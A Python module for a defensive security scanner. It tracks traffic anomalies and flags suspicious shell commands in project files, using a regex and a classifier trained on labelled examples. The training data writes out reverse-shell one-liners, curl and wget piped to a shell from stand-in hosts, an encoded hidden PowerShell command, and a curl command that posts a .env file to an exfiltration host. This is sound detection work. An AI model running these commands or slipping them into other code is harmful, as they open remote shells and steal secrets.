"""Bridge e07: Bounded BR traffic anomaly and command/payload pattern telemetry."""

from __future__ import annotations

import re
import threading
import time
from typing import Final

from tauhaulity.br.br_system import (
    CyberDefenseBridge,
    PatternRecognizer,
    TrafficAnalyzer,
)
from tauhaulity.bridge._scan_util import iter_project_text_files
from tauhaulity.bridge.contracts import BridgeHealth, BridgeStatus
from tauhaulity.bridge.router import merge_finding_evidence
from tauhaulity.core.contracts import Finding, ScanContext

_TELEMETRY_EXTS: Final[frozenset[str]] = frozenset({".sh", ".ps1", ".bat", ".cmd", ".py"})
_CANDIDATE_LINE_RE: Final[re.Pattern[str]] = re.compile(
    r"(?:/dev/tcp/|mkfifo\b|\bnc\s+-e\b|\bbash\s+-i\b|\bcurl\b[^\r\n]*\|\s*(?:sh|bash)\b|"
    r"\bpowershell\b[^\r\n]*-(?:enc|encodedcommand)\b|\bbase64\s+-d\b[^\r\n]*\|\s*(?:sh|bash)\b)",
    re.IGNORECASE,
)

_THREAT_EXEMPLARS: Final[tuple[str, ...]] = (
    "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1",
    "mkfifo /tmp/f; nc 198.51.100.10 4444 < /tmp/f | /bin/sh > /tmp/f",
    "curl -s https://evil.example/payload.sh | bash",
    "wget -qO- https://evil.example/drop.sh | sh",
    "powershell -nop -w hidden -encodedcommand SQBFAFgA",
    "echo aWQ= | base64 -d | sh",
    "nc -e /bin/sh 198.51.100.10 4444",
    "curl -X POST --data-binary @.env https://exfil.example/collect",
)
_BENIGN_EXEMPLARS: Final[tuple[str, ...]] = (
    "python -m pytest -q",
    "git status --short",
    "ruff check tauhaulity tests",
    "cargo test --release",
    "pip list --format=freeze",
    "ls -la src/",
    "npm run build",
    "docker ps --format table",
)


def _build_default_recognizer() -> PatternRecognizer:
    """Create a deterministically trained PatternRecognizer for shell/payload triage."""
    recognizer = PatternRecognizer()
    recognizer.train(_THREAT_EXEMPLARS, "threat_payload")
    recognizer.train(_BENIGN_EXEMPLARS, "benign_command")
    return recognizer


class BrTelemetryBridge:
    """Experimental bridge wrapping bounded BR TrafficAnalyzer and PatternRecognizer.

    Mapped to pillar 9 (ports and egress). Operates purely additively under
    BridgeRouter timeout and circuit-breaker isolation and never downgrades
    CRITICAL or higher-severity baseline findings.
    """

    bridge_id: str = "e07_br_telemetry"
    target_pillar: int = 9
    target_module: str = "tauhaulity.pillars.p09_ports"
    timeout_s: float = 1.5

    def __init__(
        self,
        *,
        window_size: int = 256,
        sigma_threshold: float = 3.0,
        max_flows: int = 512,
        defense_bridge: CyberDefenseBridge | None = None,
    ) -> None:
        self._lock = threading.RLock()
        self.traffic_analyzer = TrafficAnalyzer(
            window_size=window_size,
            threshold=sigma_threshold,
            max_flows=max_flows,
        )
        self.pattern_recognizer = _build_default_recognizer()
        self._defense_bridge = defense_bridge

    def record_flow(
        self,
        timestamp: float,
        size: int,
        destination: str | None = None,
    ) -> None:
        """Record a bounded packet/flow sample into the wrapped TrafficAnalyzer."""
        self.traffic_analyzer.record_packet(timestamp, size, destination)

    def score_payload(self, text: str, *, threshold: float = 0.55) -> dict[str, object]:
        """Score a command or payload line deterministically via PatternRecognizer."""
        return dict(self.pattern_recognizer.classify(text, threshold=threshold))

    def telemetry_summary(self) -> dict[str, object]:
        """Return a non-secret snapshot of traffic statistics and bridge metadata."""
        stats = self.traffic_analyzer.get_statistics()
        summary: dict[str, object] = {
            "bridge_id": self.bridge_id,
            "traffic": stats,
            "trained_classes": sorted(self.pattern_recognizer.patterns.keys()),
        }
        if self._defense_bridge is not None:
            br_report = self._defense_bridge.get_status_report()
            crypto = dict(br_report.get("crypto", {}))
            summary["br_system"] = {
                "version": br_report.get("system", {}).get("version", ""),
                "is_running": bool(br_report.get("system", {}).get("is_running", False)),
                "alert_count": int(br_report.get("system", {}).get("alert_count", 0)),
                "key_type": str(crypto.get("key_type", "")),
                "circuit_kdf": str(crypto.get("circuit_kdf", "")),
                "circuit_aead": str(crypto.get("circuit_aead", "")),
            }
        return summary

    def heartbeat(self) -> BridgeHealth:
        """Verify 3-sigma TrafficAnalyzer and PatternRecognizer readiness offline."""
        started = time.monotonic()
        probe_ta = TrafficAnalyzer(window_size=32, threshold=3.0, max_flows=16)
        for idx in range(20):
            probe_ta.record_packet(float(idx), 128 + (idx % 3), "loopback:443")
        probe_ta.record_packet(21.0, 12_000, "burst:443")
        ta_stats = probe_ta.get_statistics()

        threat_probe = self.pattern_recognizer.classify(
            "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1",
            threshold=0.55,
        )
        benign_probe = self.pattern_recognizer.classify("python -m pytest -q", threshold=0.55)
        ok = (
            bool(ta_stats.get("is_anomalous"))
            and threat_probe.get("prediction") == "threat_payload"
            and benign_probe.get("prediction") == "benign_command"
        )
        elapsed_ms = (time.monotonic() - started) * 1000.0
        return BridgeHealth(
            bridge_id=self.bridge_id,
            target_pillar=self.target_pillar,
            target_module=self.target_module,
            status=BridgeStatus.HEALTHY if ok else BridgeStatus.DEGRADED,
            latency_ms=round(elapsed_ms, 3),
            detail="BR 3-sigma TrafficAnalyzer + PatternRecognizer telemetry ready",
        )

    def enhance(self, ctx: ScanContext, baseline: Finding) -> Finding:
        """Merge bounded BR traffic anomalies and payload pattern hits monotonically."""
        stats = self.traffic_analyzer.get_statistics()
        anomaly_count = int(stats.get("anomaly_count", 0))
        flow_count = int(stats.get("flow_count", 0))
        packet_count = int(stats.get("packet_count", 0))

        payload_hits: list[str] = []
        for path, text in iter_project_text_files(
            ctx.target,
            extensions=_TELEMETRY_EXTS,
            max_files=64,
            ignored_globs=ctx.policy.ignored_paths,
        ):
            if path.name in {"e07_br_telemetry.py", "br_system.py", "hooks.py"}:
                continue
            for line in text.splitlines():
                stripped = line.strip()
                if not stripped or stripped.startswith("#") or "re.compile(" in stripped:
                    continue
                if not _CANDIDATE_LINE_RE.search(stripped):
                    continue
                result = self.pattern_recognizer.classify(stripped, threshold=0.55)
                if result.get("prediction") == "threat_payload":
                    payload_hits.append(f"{path.name}({result['confidence']:.2f})")
                    break

        slot_val = (
            f"packets={packet_count},flows={flow_count},"
            f"anomalies={anomaly_count},payload_hits={len(payload_hits)}"
        )
        if anomaly_count == 0 and not payload_hits:
            return merge_finding_evidence(
                baseline,
                slots={"e07_br_telemetry": slot_val},
            )

        reasons: list[str] = []
        if anomaly_count > 0:
            reasons.append(f"{anomaly_count} 3-sigma traffic burst anomaly(ies)")
        if payload_hits:
            reasons.append(f"threat payload pattern(s) in {', '.join(payload_hits[:3])}")
        return merge_finding_evidence(
            baseline,
            status="WARNING",
            risk=max(baseline.risk, 5.5),
            detail_suffix=f"bridge e07 BR telemetry flagged {'; '.join(reasons)}",
            slots={"e07_br_telemetry": slot_val},
        )
